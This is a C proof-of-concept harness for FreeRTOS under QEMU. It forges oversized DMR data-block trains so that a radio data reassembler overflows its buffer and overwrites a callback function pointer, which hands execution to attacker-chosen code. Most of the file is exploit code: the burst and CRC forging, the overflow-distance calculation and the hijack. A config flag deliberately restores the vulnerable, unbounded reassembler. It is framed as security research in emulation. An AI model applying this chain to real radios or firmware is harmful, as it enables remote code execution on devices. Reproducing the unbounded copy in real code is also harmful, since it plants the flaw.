/* SPDX-License-Identifier: MIT
 * FreeRTOS CK803S / QEMU -M dm32 parity harness -- FULL CHAIN.
 *
 * Proves, end to end and in QEMU, the DMR data-reassembler out-of-bounds write
 * (CWE-787 -> CWE-123) weaponized on the SAME RTOS object class as the stock
 * Baofeng DM-32 ".032" chain, but on FreeRTOS instead of uC/OS-III:
 *
 *   1. A genuine FreeRTOS task services a deferred-callback object g_defcb
 *      (fn-ptr + arg) -- the FreeRTOS twin of the uC/OS-III g_defcb the stock
 *      chain hijacks.
 *   2. The REAL RadioFoundry reassembler (core/dmr/dmrData.c, bug gated back in
 *      with CONFIG_VULN_DEMO_REASSEMBLER) is driven by an oversized train of
 *      rate-1/2 DMR data blocks. Its running offset rxBytes is never bounded,
 *      so the memcpy walks &dmrDataRxPacket.data[rxBytes] off the end of the
 *      612-byte buffer. WHERE = sum of block lengths (we pick it); WHAT = block
 *      payload (we pick it).
 *   3. We aim the walk so the overflowing block writes &shellcode onto
 *      g_defcb.fn (and an attacker value onto g_defcb.arg).
 *   4. The FreeRTOS dispatch task calls g_defcb.fn(g_defcb.arg) -> attacker
 *      code runs: PC and the first argument are attacker-controlled.
 *
 * Faithful difference from the stock bug, stated honestly: in the open
 * reassembler rxBytes is a SEPARATE static, so the overflow is a LINEAR write
 * into adjacent CPU-RAM (it cannot self-hijack its own counter into a true
 * write-what-where the way the stock layout does). We therefore place the
 * target adjacent and reach it linearly -- the write primitive and the fn-ptr
 * hijack are identical; only the addressing is linear rather than arbitrary.
 *
 * No RF anywhere: the only "sensitive action" is a shimmed TX-key that prints.
 */
#include "FreeRTOS.h"
#include "task.h"
#include "timers.h"
#include "bsp.h"
#include "dmr/dmrData.h"

/* ------------- static allocation: idle + timer-daemon task memory ------------- */
static StaticTask_t idleTCB;
static StackType_t  idleStack[configMINIMAL_STACK_SIZE];
void vApplicationGetIdleTaskMemory(StaticTask_t **tcb, StackType_t **stk, uint32_t *depth)
{ *tcb = &idleTCB; *stk = idleStack; *depth = configMINIMAL_STACK_SIZE; }

static StaticTask_t timerTCB;
static StackType_t  timerStack[configTIMER_TASK_STACK_DEPTH];
void vApplicationGetTimerTaskMemory(StaticTask_t **tcb, StackType_t **stk, uint32_t *depth)
{ *tcb = &timerTCB; *stk = timerStack; *depth = configTIMER_TASK_STACK_DEPTH; }

/* ----------------- the attack TARGET: a deferred-callback object ----------------
 * Placed by the linker (section .cpuram.target) immediately after the real
 * reassembler's CPU-RAM buffers, so the linear overflow reaches g_defcb.fn. */
typedef void (*defcb_fn)(uint32_t arg);
typedef struct { defcb_fn fn; uint32_t arg; uint32_t fired; } defcb_t;
static defcb_t g_defcb __attribute__((section(".cpuram.target")));

static volatile uint32_t g_pwned;

/* ------------- attacker payload (ANY address we make PC take proves control) ----- */
static void shellcode(uint32_t arg)
{
    g_pwned = 1u;
    uart_puts("\n>>> PWNED: attacker code executing under FreeRTOS via hijacked fn-ptr\n");
    uart_puts(">>> PC    = &shellcode      = "); uart_puthex((uint32_t)&shellcode); uart_puts("\n");
    uart_puts(">>> arg   = g_defcb.arg     = "); uart_puthex(arg);
    uart_puts("   (attacker-chosen, from the overflow payload)\n");
    uart_puts(">>> [shim] rf_tx_enable_sequence() would be invoked here -- NO RF in QEMU\n");
}

/* the benign default the dispatcher calls until g_defcb.fn is hijacked */
static void benign_defcb(uint32_t arg) { (void)arg; }

/* -------------------- forged DMR bursts (same recipe as the host PoC) ------------ */
static uint16_t crc16(const uint8_t *buf, uint8_t mask)
{
    uint16_t crc = 0;
    for (int i = 0; i < 10; i++) {
        crc ^= (uint16_t)buf[i] << 8;
        for (int b = 0; b < 8; b++)
            crc = (crc & 0x8000) ? (uint16_t)((crc << 1) ^ 0x1021) : (uint16_t)(crc << 1);
    }
    return (uint16_t)(~crc ^ (uint16_t)(((uint16_t)mask << 8) | mask));
}
static void putId(uint8_t *p, uint32_t id) { p[0] = (id >> 16) & 0xFF; p[1] = (id >> 8) & 0xFF; p[2] = id & 0xFF; }

static void makeHeader(dmrBurst_t *b, uint32_t dst, uint32_t src, uint8_t blocks)
{
    for (unsigned i = 0; i < sizeof(*b); i++) ((uint8_t *)b)[i] = 0;
    b->dataType = DMR_TYPE_DATA_HEADER; b->length = 12;
    uint8_t *h = b->payload;
    h[0] = DMR_DPF_UNCONFIRMED;
    h[1] = (uint8_t)(DMR_SAP_SHORT_DATA << 4);
    putId(&h[2], dst); putId(&h[5], src);
    h[8] = (uint8_t)(0x80 | (blocks & 0x7F));
    h[9] = 0x00;
    uint16_t c = crc16(h, 0xCC); h[10] = c >> 8; h[11] = c & 0xFF;
}
static void makeFillBlock(dmrBurst_t *b, uint8_t fill, uint8_t len)
{
    for (unsigned i = 0; i < sizeof(*b); i++) ((uint8_t *)b)[i] = 0;
    b->dataType = DMR_TYPE_RATE_1_2; b->length = len;
    for (uint8_t i = 0; i < len; i++) b->payload[i] = fill;
}
static void makeByteBlock(dmrBurst_t *b, const uint8_t *src, uint8_t len)
{
    for (unsigned i = 0; i < sizeof(*b); i++) ((uint8_t *)b)[i] = 0;
    b->dataType = DMR_TYPE_RATE_1_2; b->length = len;
    for (uint8_t i = 0; i < len; i++) b->payload[i] = src[i];
}

/* drive the real reassembler so the overflow lands [scAddr|arg] at data[D] */
static void reasm_attack(uint32_t D, uint32_t scAddr, uint32_t arg)
{
    dmrDataRxReset();
    dmrBurst_t hdr; makeHeader(&hdr, 0xFF0002u, 9997008u, 120);
    if (dmrDataRxBurst(&hdr) != DMR_DATA_RX_NONE) { uart_puts("[attack] header rejected (harness bug)\n"); return; }

    dmrBurst_t blk; uint32_t rx = 0;
    while (rx + DMR_BURST_PAYLOAD_MAX <= D) { makeFillBlock(&blk, 0xAA, DMR_BURST_PAYLOAD_MAX); dmrDataRxBurst(&blk); rx += DMR_BURST_PAYLOAD_MAX; }
    if (rx < D) { makeFillBlock(&blk, 0xAA, (uint8_t)(D - rx)); dmrDataRxBurst(&blk); rx = D; }

    uint8_t payload[8] = {
        (uint8_t)(scAddr), (uint8_t)(scAddr >> 8), (uint8_t)(scAddr >> 16), (uint8_t)(scAddr >> 24),
        (uint8_t)(arg),    (uint8_t)(arg >> 8),    (uint8_t)(arg >> 16),    (uint8_t)(arg >> 24),
    };
    makeByteBlock(&blk, payload, 8);     /* <-- the OOB write that overwrites g_defcb.fn/.arg */
    dmrDataRxBurst(&blk);
}

/* -------------------- tasks -------------------- */
static void dispatchTask(void *a)
{
    (void)a;
    for (;;) {
        if (g_defcb.fn != benign_defcb) {
            uart_puts("\n[dispatch] g_defcb.fn CHANGED under me: "); uart_puthex((uint32_t)g_defcb.fn);
            uart_puts("  (was benign "); uart_puthex((uint32_t)&benign_defcb); uart_puts(")\n");
            uart_puts("[dispatch] calling g_defcb.fn(g_defcb.arg) ...\n");
            g_defcb.fn(g_defcb.arg);
            vTaskSuspend(NULL);
        }
        vTaskDelay(pdMS_TO_TICKS(40));
    }
}

/* The attacker-chosen PC for the EPC proof. Any even value works; this matches
 * the ucos3 bug#1 EPC proof's value so the two runs read 1:1. */
#define EPC_INJECTED_PC   0x77767574u

static void attackTask(void *a)
{
    (void)a;
    vTaskDelay(pdMS_TO_TICKS(250));
    uint32_t data0   = (uint32_t)&dmrDataRxPacket.data[0];
    uint32_t fnfield = (uint32_t)&g_defcb;              /* g_defcb.fn is at offset 0 */
    uint32_t D       = fnfield - data0;

#if defined(EPC_PROOF) && EPC_PROOF
    uint32_t pc = EPC_INJECTED_PC;     /* arbitrary attacker PC -> fault oracle proves PC control */
#else
    uint32_t pc = (uint32_t)&shellcode; /* valid attacker code -> executes under FreeRTOS */
#endif

    uart_puts("\n[attack] REAL RadioFoundry reassembler, oversized DMR data train\n");
    uart_puts("[attack] &dmrDataRxPacket.data[0] = "); uart_puthex(data0); uart_puts("\n");
    uart_puts("[attack] &g_defcb (target fn-ptr) = "); uart_puthex(fnfield); uart_puts("\n");
    uart_puts("[attack] injected PC (fn-ptr value)= "); uart_puthex(pc);
#if defined(EPC_PROOF) && EPC_PROOF
    uart_puts("   (EPC proof: arbitrary attacker-chosen address)\n");
#else
    uart_puts("   (&shellcode)\n");
#endif
    uart_puts("[attack] linear overflow distance D = "); uart_putdec(D);
    uart_puts(" bytes past data[0] -> ~"); uart_putdec(D / DMR_BURST_PAYLOAD_MAX); uart_puts(" blocks\n");

    if (D == 0u || D > 127u * DMR_BURST_PAYLOAD_MAX) {
        uart_puts("[attack] ABORT: target not within a 7-bit block train (layout changed)\n");
        vTaskSuspend(NULL);
    }

#if defined(EPC_PROOF) && EPC_PROOF
    uart_puts("[attack] EPC PROOF: when the dispatch task calls the hijacked fn-ptr, control\n");
    uart_puts("[attack] transfers to "); uart_puthex(pc); uart_puts(" -> the CPU faults fetching there,\n");
    uart_puts("[attack] and the fault oracle should report EPC == that exact injected value.\n");
#endif

    reasm_attack(D, pc, 0x00C0FFEEu);

    vTaskDelay(pdMS_TO_TICKS(400));
    uart_puts("\n[attack] after the train: g_defcb.fn = "); uart_puthex((uint32_t)g_defcb.fn);
    uart_puts("  g_defcb.arg = "); uart_puthex(g_defcb.arg); uart_puts("\n");
    vTaskDelay(pdMS_TO_TICKS(200));
#if defined(EPC_PROOF) && EPC_PROOF
    /* In EPC mode the dispatch task's call faults and the oracle spins forever,
     * so this point is normally not reached; printed only if the jump didn't fault. */
    uart_puts("\n[RESULT] (EPC mode) expected a CPU fault with EPC == "); uart_puthex(EPC_INJECTED_PC);
    uart_puts(" -- see the fault oracle output above.\n");
#else
    if (g_pwned)
        uart_puts("\n[RESULT] FULL CHAIN VERIFIED: real reassembler OOB write -> fn-ptr hijack -> attacker code under FreeRTOS.\n");
    else
        uart_puts("\n[RESULT] chain did NOT fire -- see the trace above.\n");
#endif
    vTaskSuspend(NULL);
}

int main(void)
{
    bsp_cpuram_zero();
    g_defcb.fn = benign_defcb; g_defcb.arg = 0; g_defcb.fired = 0;

    uart_puts("\n==== FreeRTOS CK803S parity harness (QEMU -M dm32) -- FULL CHAIN ====\n");
    uart_puts("[boot] real RadioFoundry FreeRTOS port + kernel; CONFIG_VULN_DEMO_REASSEMBLER="
#if defined(CONFIG_VULN_DEMO_REASSEMBLER) && CONFIG_VULN_DEMO_REASSEMBLER
              "1 (stock bug restored)\n");
#else
              "0 (shipping bounds guard present)\n");
#endif

    xTaskCreate(dispatchTask, "disp",   configMINIMAL_STACK_SIZE, (void *)0, 2, (TaskHandle_t *)0);
    xTaskCreate(attackTask,   "attack", configMINIMAL_STACK_SIZE * 2, (void *)0, 3, (TaskHandle_t *)0);

    vTaskStartScheduler();
    for (;;) {}
}
